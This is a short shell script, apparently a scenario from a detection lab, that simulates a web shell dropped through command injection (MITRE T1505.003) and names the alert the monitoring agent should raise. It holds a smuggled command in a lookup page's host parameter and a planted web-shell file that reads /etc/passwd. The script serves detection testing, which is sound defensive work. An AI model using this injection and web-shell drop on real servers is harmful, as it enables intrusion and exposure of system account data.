#!/bin/sh
# Scenario 1 - Web shell dropped through command injection (MITRE T1505.003).
# The attacker exploits the vulnerable lookup page to write a PHP-style web
# shell into the web root. The agent sees a new file under /var/www/html and
# attributes it to the www-data process spawned by the web server.
. "$(dirname "$0")/lib.sh"

say "Scenario 1: web shell via command injection (T1505.003)"
step "curl '$WEB/lookup?host=localhost; <inject>'  -> write /var/www/html/shell.sh"
web_exec "echo '#!/bin/sh' > /var/www/html/shell.sh; echo 'id; cat /etc/passwd' >> /var/www/html/shell.sh; chmod 755 /var/www/html/shell.sh"
note "Dropped /var/www/html/shell.sh as www-data."
note "Expect: HIGH 'possible web shell', actor www-data via the web app process."
pause
